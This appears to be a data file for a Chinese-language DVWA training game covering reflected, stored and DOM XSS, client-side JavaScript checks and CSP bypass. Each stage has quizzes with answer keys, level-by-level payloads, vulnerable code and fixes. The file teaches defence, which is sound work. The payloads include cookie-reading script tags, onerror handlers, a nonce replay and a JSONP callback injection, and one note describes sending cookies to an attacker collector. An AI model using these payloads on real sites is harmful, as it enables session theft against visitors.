/* 第二章 · 幻术剧场 */
(function () {
  const S = window.GAME_DATA.stages;

  S.push({
    id: 'xss_r',
    no: '06',
    region: 'illusion',
    cn: '反射型 XSS',
    en: 'Reflected Cross-Site Scripting',
    glyph: 'XSS',
    tagline: '回声走廊：你的话原样唱回给访客',
    cwe: 'CWE-79',
    owasp: 'A03:2021 · Injection',
    source: 'vulnerabilities/xss_r/source/low.php',
    objective: '让脚本在访客的浏览器里执行，从而读取当前登录用户的 Cookie。',
    story: '回声走廊会把你的问候原样送回来：“Hello ___”。如果送回来的是 HTML 而不是文字，访客的浏览器就会把它当成代码执行。真正的目标不是服务器，而是下一个走进走廊的人。',
    recon: {
      q: '反射型 XSS 的恶意脚本主要“住”在哪里？',
      hint: '它会不会一直留在服务器上？',
      options: [
        '永久保存在服务器的数据库里',
        '藏在单次请求的响应中，需要诱导受害者访问构造好的链接',
        '只存在于攻击者自己的浏览器缓存里',
        '只可能出现在上传的图片文件里'
      ],
      answer: 1,
      explain: '反射型 XSS 不落库：服务器把当前请求里的恶意输入原样反射进页面。攻击者需要把构造好的 URL 发给受害者，脚本只在受害者打开链接时执行一次。'
    },
    exploit: {
      kind: 'terminal',
      brief: 'Low 层把 name 原样拼进 <pre>Hello {name}</pre>。构造一段输入，让访客浏览器执行脚本并读取 document.cookie（本页仅做文字模拟，不执行真实脚本）。',
      inputLabel: 'name 参数',
      prompt: 'GET /vulnerabilities/xss_r/?name=',
      placeholder: '访客你好',
      actionLabel: '发送给访客',
      hint: '直接注入脚本标签：<script>alert(document.cookie)</script>；High 层则可以用事件属性：<img src=x onerror=alert(1)>'
    },
    defense: {
      q: '要防住反射型 XSS，下面哪项组合最到位？',
      hint: '对照 DVWA Impossible 层：它用了哪个函数？',
      options: [
        '在 JS 里用正则把 <script> 删掉',
        '输出到 HTML 前用 htmlspecialchars() 做上下文编码，并配合 CSP 与 HttpOnly Cookie',
        '只允许 GET 请求并限制参数长度',
        '把页面文字改成英文'
      ],
      answer: 1,
      explain: '输出编码把 < > & " \' 变成实体，浏览器不再把输入解析成标签；CSP 让即便有漏网脚本也难以执行或外带数据；HttpOnly 则让脚本读不到会话 Cookie。'
    },
    guide: {
      low: {
        title: 'Low · 原样回声',
        idea: '输入未经任何编码就进入 HTML 正文，直接注入脚本标签即可执行。',
        payload: '<script>alert(document.cookie)</script>',
        code: String.raw`$html .= '<pre>Hello ' . $_GET['name'] . '</pre>';`,
        note: 'DVWA 帮助里的最小验证 payload 是 <script>alert("XSS")</script>；实战中要读取 Cookie 可用 new Image().src 指向攻击者收集端。'
      },
      medium: {
        title: 'Medium · 大小写绕过黑名单',
        idea: 'str_replace 只删除小写的 <script>，而且只做一次；改大小写或换标签就能绕过。',
        payload: '<sCrIpT>alert(1)</sCrIpT> 或 <img src=x onerror=alert(1)>',
        code: String.raw`$name = str_replace('<script>', '', $_GET['name']);
$html .= "<pre>Hello {$name}</pre>";`,
        note: 'HTML 标签名不区分大小写；黑名单还会被嵌套写法（如 <scr<script>ipt>）、属性事件、其他标签绕过。'
      },
      high: {
        title: 'High · 禁了 script，没禁事件',
        idea: 'preg_replace 不区分大小写地删除形似 script 的标签，但 HTML 事件属性（onerror/onload/onfocus）仍是脚本入口。',
        payload: '<img src=x onerror=alert(1)>',
        code: String.raw`$name = preg_replace('/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t/i', '', $_GET['name']);
$html .= "<pre>Hello {$name}</pre>";`,
        note: '只要允许任意 HTML 标签与属性，攻击面就远不止 script：svg、iframe、details、input autofocus 等都能携带事件。'
      },
      impossible: {
        title: 'Impossible · 输出编码 + CSRF Token',
        idea: '用 htmlspecialchars() 把所有会影响 HTML 结构的字符转成实体，同时校验 token。',
        code: String.raw`$name = htmlspecialchars($_GET['name']);
$html .= "<pre>Hello {$name}</pre>";`,
        note: '还要注意“输出上下文”：HTML 正文、属性、URL、JavaScript 字符串需要的编码不同；必要时使用带 ENT_QUOTES 的 htmlspecialchars 或专用编码库。'
      }
    },
    rune: {
      glyph: '编',
      name: '上下文输出编码',
      en: 'Contextual Output Encoding',
      principle: '在数据即将进入 HTML/属性/URL/JS 的那一刻，按目标上下文编码；黑名单永远慢一步。',
      code: String.raw`echo '<pre>Hello ' . htmlspecialchars($name, ENT_QUOTES | ENT_SUBSTITUTE, 'UTF-8') . '</pre>';`
    }
  });

  S.push({
    id: 'xss_s',
    no: '07',
    region: 'illusion',
    cn: '存储型 XSS',
    en: 'Stored Cross-Site Scripting',
    glyph: '存',
    tagline: '被写进墙里的咒语，会念给每个路人听',
    cwe: 'CWE-79',
    owasp: 'A03:2021 · Injection',
    source: 'vulnerabilities/xss_s/source/low.php',
    objective: '把一段脚本永久写进留言板，让所有访问者都中招——例如被重定向到你的页面。',
    story: '幻术剧场有一面留言墙。Low 层的墙会把留言原样刻上去；Medium 层只擦掉了“留言内容”里的危险词，却忘了“署名”；High 层删掉了 script 字样，却没挡住事件属性。这道咒语一旦刻上去，每个路过的人都会听见。',
    recon: {
      q: '存储型 XSS 为什么比反射型更危险？',
      hint: '想想“需要受害者点链接吗”。',
      options: [
        '因为存储型 XSS 不需要输入',
        '因为恶意内容被保存在服务器端，任何访问该页面的用户都会执行，无需专门诱导点击',
        '因为数据库会自动执行 JavaScript',
        '因为存储型 XSS 只影响管理员'
      ],
      answer: 1,
      explain: '反射型需要逐个投递链接；存储型把 payload 留在数据库、评论、昵称或日志里，只要页面渲染它，所有访问者都会中招，属于持久化、可扩散的影响。'
    },
    exploit: {
      kind: 'terminal',
      brief: '在留言板的署名（name）字段提交一段会执行的 HTML/JS。Low 层不会过滤；High 层删除了 script 标签，所以可以考虑事件属性。目标：让留言墙写入成功并触发脚本（文字模拟）。',
      inputLabel: '署名 txtName',
      prompt: 'POST /vulnerabilities/xss_s/   txtName=',
      placeholder: '矿工甲',
      actionLabel: '刻上留言墙',
      hint: 'Low 可直接用 <script>alert(1)</script>；想绕过 script 黑名单可用 <img src=x onerror=alert(1)>。DVWA 目标还包括重定向：<script>window.location="//example.test"</script>'
    },
    defense: {
      q: '留言板要同时防住存储型 XSS，哪组修复最完整？',
      hint: '注意 Medium 层只修了一个字段的教训。',
      options: [
        '只对 message 字段使用 strip_tags()',
        'name 与 message 都按输出上下文编码，入库用预处理语句，并叠加 CSP',
        '把留言板改成只有管理员能看',
        '限制每条留言最多 100 个字'
      ],
      answer: 1,
      explain: '存储型 XSS 的根因在“渲染输出”而非“写入数据库”。入库用预处理解决 SQL 注入；输出时对 name、message 以及其他所有回显字段做编码；CSP 作为最后一道保险。'
    },
    guide: {
      low: {
        title: 'Low · 哪一栏都能下毒',
        idea: 'name 与 message 都未做 XSS 防护，提交后在留言墙原样渲染。',
        payload: 'name 或 message：<script>alert("XSS")</script>',
        code: String.raw`$message = stripslashes($_POST['mtxMessage']);
$name = stripslashes($_POST['txtName']);
// 直接 mysqli_real_escape_string 后入库，输出时不做 HTML 编码
$query = "INSERT INTO guestbook (comment, name) VALUES ('$message', '$name');";`,
        note: 'mysqli_real_escape_string 只防 SQL 注入，不防 XSS。DVWA 本题目标是把所有访客重定向到指定页面，可用跳转型 payload。'
      },
      medium: {
        title: 'Medium · 只洗了留言，没洗署名',
        idea: 'message 用 strip_tags + htmlspecialchars 处理了，但 name 只删了小写 <script>。把 payload 放进署名，并改用大小写。',
        payload: 'name：<sCriPt>alert(1)</sCriPt>',
        code: String.raw`$message = strip_tags(addslashes($message));
$message = htmlspecialchars($message);
$name = str_replace('<script>', '', $name);   // 只删小写，且只删一次
$query = "INSERT INTO guestbook (comment, name) VALUES ('$message', '$name');";`,
        note: '教训：同一份数据若在多个字段/页面出现，每个输出点都必须同等防护。'
      },
      high: {
        title: 'High · 过滤了 script，漏了事件',
        idea: '两个字段都用正则移除 script 字样，但 <img onerror=...> 等事件属性不需要 script 标签。',
        payload: 'name：<img src=x onerror=alert(1)>',
        code: String.raw`$name = preg_replace('/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t/i', '', $name);
// 入库后直接输出到留言列表`,
        note: 'DVWA 帮助里的目标仍是重定向所有人；任何能执行 JS 的标签/事件都可以达成。'
      },
      impossible: {
        title: 'Impossible · 每个字段都编码 + 预处理',
        idea: 'name 与 message 都先 stripslashes，再 htmlspecialchars 输出编码，并用 PDO 预处理写入。',
        code: String.raw`$message = htmlspecialchars($message);
$name = htmlspecialchars($name);
$data = $db->prepare('INSERT INTO guestbook (comment, name) VALUES (:message, :name);');
$data->bindParam(':message', $message, PDO::PARAM_STR);
$data->bindParam(':name', $name, PDO::PARAM_STR);
$data->execute();`,
        note: '如果业务确实需要富文本，应使用成熟的白名单净化库（如 DOMPurify、HTMLPurifier），而不是自己写正则。'
      }
    },
    rune: {
      glyph: '疑',
      name: '持久化数据也不可信任',
      en: 'Never Trust Stored Data',
      principle: '数据入库不代表洗白；每次输出到页面时仍要按上下文编码，入口只做必要的格式校验。',
      code: String.raw`// 输出时编码，而不是只在入库时删关键词
echo htmlspecialchars($row['comment'], ENT_QUOTES, 'UTF-8');`
    }
  });

  S.push({
    id: 'xss_d',
    no: '08',
    region: 'illusion',
    cn: 'DOM 型 XSS',
    en: 'DOM-Based Cross-Site Scripting',
    glyph: 'DOM',
    tagline: '服务器从没见过你的 payload',
    cwe: 'CWE-79',
    owasp: 'A03:2021 · Injection',
    source: 'vulnerabilities/xss_d/index.php',
    objective: '利用浏览器端 JavaScript 的取值与写入，在访客页面执行任意脚本。',
    story: '幻术剧场的语言选择框会在浏览器里读取地址栏参数，再 document.write 进 <option>。High 层终于学会在服务端只放行四种语言——可 URL 的 # 片段根本不会发给服务器。',
    recon: {
      q: 'DOM 型 XSS 的“注入点”通常发生在哪里？',
      hint: 'payload 会出现在服务器的访问日志/响应里吗？',
      options: [
        '服务器拼接 SQL 时',
        '浏览器端 JavaScript 把 URL 等不可信数据写入 DOM（如 document.write、innerHTML）时',
        '数据库插入留言时',
        '服务器设置 Cookie 响应头时'
      ],
      answer: 1,
      explain: 'DOM 型 XSS 完全发生在客户端：JS 从 location、referrer、postMessage 等来源取值，再写入 sink（document.write、innerHTML、eval 等）。服务端响应可能完全正常，所以传统 WAF 很难看到 payload。'
    },
    exploit: {
      kind: 'terminal',
      brief: 'High 层在服务端把 default 白名单限制为 French / English / German / Spanish，只读服务器拿到的参数。利用浏览器不会发送给服务器的 URL 片段，把脚本送进客户端的 document.write。',
      inputLabel: 'default 参数（含 # 片段）',
      prompt: 'GET /vulnerabilities/xss_d/?default=',
      placeholder: 'English',
      actionLabel: '交给浏览器',
      hint: '服务端只看到 # 前面合法的 English；把 payload 放到 # 后面：English#<script>alert(1)</script>'
    },
    defense: {
      q: '在仍然需要展示语言名称的前提下，哪种 DOM 写法最安全？',
      hint: 'DOM API 里有“当文本插入”和“当 HTML 插入”两类方法。',
      options: [
        '继续用 document.write，但把 script 替换成空字符串',
        '用 textContent / createElement 配合合法值白名单，避免把不可信数据交给 innerHTML/document.write',
        '把整个页面改成 iframe 嵌入',
        '只检查 location.search，不检查 location.hash'
      ],
      answer: 1,
      explain: '安全做法是选安全的 sink：把数据当作文本写进 DOM（textContent、createElement + textContent），并对可接受的取值做白名单校验；若必须渲染富文本，用 DOMPurify 等成熟净化库。'
    },
    guide: {
      low: {
        title: 'Low · 参数直接写进页面',
        idea: 'JS 读取 location.href 里 default= 后的整段内容，document.write 进 <option>，没有任何过滤。',
        payload: '?default=English<script>alert(1)</script>',
        code: String.raw`var lang = document.location.href.substring(document.location.href.indexOf("default=")+8);
document.write("<option value='" + lang + "'>" + decodeURI(lang) + "</option>");`,
        note: 'DVWA 帮助给出的最小示例：/vulnerabilities/xss_d/?default=English<script>alert(1)</script>'
      },
      medium: {
        title: 'Medium · 先跳出 select，再带事件',
        idea: '服务端用 stripos 拦截含 "<script" 的参数，但不影响其他标签。先闭合 <option> 与 <select>，再插入带 onerror 的图片。',
        payload: "?default=English></option></select><img src='x' onerror='alert(1)'>",
        code: String.raw`if (stripos($default, "<script") !== false) {
    header("location: ?default=English");
    exit;
}`,
        note: '过滤只发生在服务器端针对 "<script"；在客户端注入其他 HTML 标签与事件属性同样能执行脚本。'
      },
      high: {
        title: 'High · 用 # 片段绕过白名单',
        idea: '服务端白名单只校验 $_GET[\'default\']，而 URL 的 # 之后不会发送给服务器；浏览器端 JS 读取的是完整 location.href，仍然能拿到 # 后的内容。',
        payload: '?default=English#<script>alert(1)</script>',
        code: String.raw`// 服务端只允许 French / English / German / Spanish
// 客户端仍然执行：
var lang = document.location.href.substring(document.location.href.indexOf("default=")+8);`,
        note: '一旦 JS 取值来源是完整 URL（含 hash），服务端白名单就对它无能为力。修复必须在客户端 sink 处，而不是只靠服务端过滤。'
      },
      impossible: {
        title: 'Impossible · 不再解码 URL 片段',
        idea: 'DVWA 在 Impossible 层取消了对 URL 取值的 decodeURI，浏览器默认会保留百分号编码，使注入的尖括号无法变成真实标签；根本上还应避免 document.write 与不可信数据。',
        code: String.raw`// Impossible: 不再调用 decodeURI(lang)
document.write("<option value='" + lang + "'>" + lang + "</option>");
// 更彻底的修复：用 createElement('option') + textContent，并做值白名单校验`,
        note: '不要只依赖“浏览器默认编码”这种偶然性；选择安全 API 与白名单才是可验证的修复。'
      }
    },
    rune: {
      glyph: 'DOM',
      name: '安全 DOM 写入',
      en: 'Safe DOM Sinks',
      principle: '把不可信数据当文本写入（textContent），不要交给 innerHTML、document.write、eval 等危险 sink。',
      code: String.raw`const option = document.createElement('option');
option.textContent = allowed.includes(lang) ? lang : 'English';
select.appendChild(option);`
    }
  });

  S.push({
    id: 'javascript',
    no: '09',
    region: 'illusion',
    cn: '客户端 JavaScript 校验',
    en: 'Client-Side JavaScript Attacks',
    glyph: 'JS',
    tagline: '锁画在纸上，钥匙也画在纸上',
    cwe: 'CWE-602',
    owasp: 'A04:2021 · Insecure Design',
    source: 'vulnerabilities/javascript/source/low.php',
    objective: '提交短语 "success"，并让页面自己计算的 token 通过校验。',
    story: '剧场门口有一张表单，Phrase 默认为 ChangeMe，旁边显示一个由页面脚本生成的 token。只有 token 与 phrase 匹配才能进场。问题是：生成 token 的公式就写在你面前。',
    recon: {
      q: 'Low 层把 token 的生成与比对都放在浏览器里。它的根本缺陷是什么？',
      hint: '如果用户能改 JavaScript，什么还能被信任？',
      options: [
        'MD5 算法不够长',
        '校验逻辑完全在客户端，用户可以读取、计算甚至直接改写 token',
        '页面没有使用 HTTPS',
        'rot13 的位移量太小'
      ],
      answer: 1,
      explain: '任何下发到浏览器的代码与数据都在用户控制之下：可以读源码、在控制台调用函数、改 DOM，甚至绕过页面直接伪造请求。客户端校验只能当体验优化，不能当安全边界。'
    },
    exploit: {
      kind: 'js_console',
      brief: 'Low 层页面里：generate_token() 会把 token 设为 md5(rot13(phrase))。把 Phrase 改成 success，让 token 同步更新，再提交表单。',
      hint: '先把 Phrase 输入框改成 success，然后点击控制台里的 generate_token() 按钮（或按回车运行），最后提交。',
      actionLabel: '提交表单'
    },
    defense: {
      q: '客户端 JavaScript 校验应该被放在什么位置？',
      hint: '想想“服务端能不能相信浏览器交上来的结果”。',
      options: [
        '只要把 JS 混淆到看不懂，就可以作为安全校验',
        '可以同时用于即时提示，但真正的校验、授权与令牌签发必须在服务端完成',
        '把 token 放进隐藏 input 就安全了',
        '用 SHA-256 替换 MD5 后就安全了'
      ],
      answer: 1,
      explain: '混淆、哈希、隐藏字段都挡不住拥有浏览器的用户。服务端必须自己验证请求的合法性，例如由服务端根据会话生成一次性令牌并校验，而不是相信前端算出的“我通过了”。'
    },
    guide: {
      low: {
        title: 'Low · 在控制台调用页面函数',
        idea: '生成 token 的函数就在页面里。把 phrase 改为 success，再执行 generate_token() 让 token 同步，最后提交。',
        payload: "Phrase = success → 控制台执行 generate_token() → Submit",
        code: String.raw`function rot13(inp) {
    return inp.replace(/[a-zA-Z]/g, function(c) {
        return String.fromCharCode((c <= "Z" ? 90 : 122) >= (c = c.charCodeAt(0) + 13) ? c : c - 26);
    });
}
function generate_token() {
    var phrase = document.getElementById("phrase").value;
    document.getElementById("token").value = md5(rot13(phrase));
}`,
        note: '服务端校验的是：phrase == "success" 且 token == md5(str_rot13("success"))。'
      },
      medium: {
        title: 'Medium · 读压缩后的 JS，找 setTimeout',
        idea: '脚本被拆到独立文件并压缩。用浏览器 Pretty Print 格式化后，找到 setTimeout 调用的 do_elsesomething("XX")，它把 "XX" + phrase + "XX" 反转后写入 token。',
        payload: 'Phrase = success → token = XXsseccusXX（即反转 "XXsuccessXX"）',
        code: String.raw`function do_something(e){for(var t="",n=e.length-1;n>=0;n--)t+=e[n];return t}
setTimeout(function(){do_elsesomething("XX")},300);
function do_elsesomething(e){
    document.getElementById("token").value=do_something(e+document.getElementById("phrase").value+"XX")
}`,
        note: '服务端校验 token == strrev("XXsuccessXX")。也可以直接把 phrase 改成 success 后等 300ms 让页面自动算 token。'
      },
      high: {
        title: 'High · 去混淆，按顺序调用三个函数',
        idea: 'DVWA 用两层工具混淆了 high.js。先格式化解混淆或抓包替换成可读版本，理清函数调用顺序与参数，再在控制台按正确顺序执行。服务端最终校验的是嵌套哈希。',
        payload: 'token = sha256( sha256( "XX" + reverse("success") ) + "ZZ" )',
        code: String.raw`// 服务端校验逻辑（index.php）
if ($token == hash("sha256", hash("sha256", "XX" . strrev("success")) . "ZZ")) {
    $message = "<p style='color:red'>Well done!</p>";
}`,
        note: '关键不是硬算哈希，而是理解“前端逻辑可被完全复现”。可借助去混淆工具、Pretty Print 与断点单步跟踪。'
      },
      impossible: {
        title: 'No Impossible · 不能信任浏览器',
        idea: 'DVWA 没有为这一关设置 Impossible 层：只要校验逻辑交给客户端，用户就能篡改或复现。',
        code: String.raw`// DVWA: "You can never trust anything that comes from the user..."
// 正确做法：敏感判定放在服务端，前端只做输入提示与交互体验`,
        note: '如果业务需要“防机器人”，也应使用服务端限流、行为风控与不可预测的一次性令牌，而不是前端算式。'
      }
    },
    rune: {
      glyph: '服',
      name: '服务端权威校验',
      en: 'Server-Side Enforcement',
      principle: '所有安全判断都在服务端完成；客户端校验只改善体验，不作为信任依据。',
      code: String.raw`// 前端只提示；服务端独立校验并签发一次性令牌
if (!hash_equals($_SESSION['action_token'], $_POST['token'] ?? '')) {
    http_response_code(403); exit('invalid token');
}`
    }
  });

  S.push({
    id: 'csp',
    no: '10',
    region: 'illusion',
    cn: 'CSP 绕过',
    en: 'Content Security Policy Bypass',
    glyph: 'CSP',
    tagline: '规则书写得再长，也会留一道缝',
    cwe: 'CWE-1021',
    owasp: 'A05:2021 · Security Misconfiguration',
    source: 'vulnerabilities/csp/source/low.php',
    objective: '读懂 Content-Security-Policy，找出实现中的缝隙，让外部脚本在页面里执行。',
    story: '剧场门口贴了一张新的规则书：Content-Security-Policy: script-src ...。它列出允许放行脚本的来源。Low 层的名单太长太松；Medium 层的 nonce 像刻在石碑上一样从不变化；High 层信任了一个会按参数返回代码的 JSONP 接口。',
    recon: {
      q: '关于 CSP，下面哪种理解是正确的？',
      hint: 'CSP 是保险，不是万能药。',
      options: [
        '只要配置了 CSP，页面就再也不会出现 XSS',
        'CSP 限制页面可加载/执行哪些资源，是降低 XSS 影响的纵深防御，不能替代输出编码',
        'CSP 是数据库层面的访问控制',
        'CSP 只能拦截图片，不能限制脚本'
      ],
      answer: 1,
      explain: 'CSP 通过来源白名单、nonce/hash、对象限制等减少脚本注入与数据外带，但配置错误（过宽域名、复用 nonce、JSONP、unsafe-inline）会留下绕过面，而且它不能修复服务端输出编码缺失。'
    },
    exploit: {
      kind: 'csp_audit',
      brief: '当前响应头：Content-Security-Policy: script-src \'self\' https://cdn.arena.test。下面四个候选脚本，哪一个会被浏览器允许并执行？',
      hint: '必须同时满足两点：来源在 script-src 名单内，并且服务器以 JavaScript 的 MIME 类型返回它。',
      answer: 1,
      options: [
        { label: '内联脚本', meta: '<script>alert(1)</script>', desc: '直接写进页面 HTML' },
        { label: 'cdn.arena.test/lib.js', meta: 'Content-Type: application/javascript', desc: '来自白名单源，且是正常 JS 文件' },
        { label: 'cdn.arena.test/notes.txt', meta: 'Content-Type: text/plain', desc: '来源在白名单，但服务器把它当纯文本返回' },
        { label: 'evil.example/x.js', meta: 'Content-Type: application/javascript', desc: '站外脚本，来源不在白名单' }
      ]
    },
    defense: {
      q: '以下哪种 CSP 策略最稳健？',
      hint: 'nonce 应该每次请求都不同，并且不要放行任意来源。',
      options: [
        "script-src 'self' 'unsafe-inline' *",
        "default-src 'self'; script-src 'self' 'nonce-每次请求随机生成' 'strict-dynamic'; object-src 'none'; base-uri 'self'",
        'default-src *',
        "script-src https://* data:"
      ],
      answer: 1,
      explain: '严格策略默认拒绝、每次请求轮换 nonce、用 strict-dynamic 管理可信脚本链，并限制 object/base 等注入面；避免 unsafe-inline、通配符与不受控的 JSONP 端点。'
    },
    guide: {
      low: {
        title: 'Low · 在白名单里找一个能放 JS 的源',
        idea: 'script-src 允许 self 以及一长串外部域名。只要其中某个允许的域名能托管一个内容为 JS 的文件，就能被页面加载执行。',
        payload: "include = https://digi.ninja/dvwa/alert.js",
        code: String.raw`$headerCSP = "Content-Security-Policy: script-src 'self' https://pastebin.com hastebin.com www.toptal.com example.com code.jquery.com https://ssl.google-analytics.com https://digi.ninja ;";
header($headerCSP);
// 页面把 include 参数直接放进 <script src='...'></script>`,
        note: 'DVWA 自带链接里：alert.js / cookie.js 可以执行；alert.txt 因 MIME 不是 JS 被拒；forced_download.js 带 Content-Disposition: attachment 被拒；wrong_content_type.js 被强制设为纯文本被拒。'
      },
      medium: {
        title: 'Medium · nonce 从来不变',
        idea: '策略里有 unsafe-inline 与一个写死的 nonce。nonce 每次请求都一样，等于公开的通行证：给注入的 script 标签带上同一个 nonce 即可执行。',
        payload: '<script nonce="TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA=">alert(1)</script>',
        code: String.raw`$headerCSP = "Content-Security-Policy: script-src 'self' 'unsafe-inline' 'nonce-TmV2ZXIgZ29pbmcgdG8gZ2l2ZSB5b3UgdXA=';";
// Base64 解码后其实是一句玩笑话：Never going to give you up
// 页面把 include 参数原样输出
echo $_POST['include'];`,
        note: 'nonce 必须每次响应随机生成、不可预测且只用一次；同时不要保留 unsafe-inline，否则 nonce 的意义会被削弱。'
      },
      high: {
        title: 'High · JSONP 把回调名交给了攻击者',
        idea: 'CSP 只允许 self，看似安全；但同源的 source/jsonp.php 会把 callback 参数原样拼进返回的 JS。加载该 JSONP 地址，就能让同源脚本执行任意函数名。',
        payload: 'source/jsonp.php?callback=alert(document.domain)//',
        code: String.raw`// high.js 原本发起：source/jsonp.php?callback=solveSum
// jsonp.php：
$callback = $_GET['callback'];
echo $callback . "(" . json_encode(array("answer" => "15")) . ")";
// 返回：alert(document.domain)//({"answer":"15"})`,
        note: '可以用代理拦截并修改请求的 callback 参数，或替换响应内容。CSP 信任的是“源”，但该源上的动态接口把代码控制权交给了输入。'
      },
      impossible: {
        title: 'Impossible · 固定回调名 + 收紧策略',
        idea: 'JSONP 端点不再接受任意 callback，只返回写死的 solveSum(...)；CSP 只允许 self 外部脚本。',
        code: String.raw`// source/jsonp_impossible.php 固定回调，不读取用户提供的函数名
// CSP: script-src 'self';
echo "solveSum(" . json_encode(array("answer" => "15")) . ")";`,
        note: '长期方案是用 JSON + fetch 取代 JSONP，配合 CORS 白名单；CSP 用 nonce/hash 或 strict-dynamic 限制可执行脚本。'
      }
    },
    rune: {
      glyph: '盾',
      name: '严格 CSP 策略',
      en: 'Strict Content Security Policy',
      principle: '默认拒绝、nonce/hash 每次随机、杜绝 JSONP 与通配符；CSP 是纵深防御，不代替编码。',
      code: String.raw`Content-Security-Policy:
  default-src 'self';
  script-src 'self' 'nonce-$RANDOM_PER_REQUEST' 'strict-dynamic';
  object-src 'none';
  base-uri 'self';`
    }
  });
})();
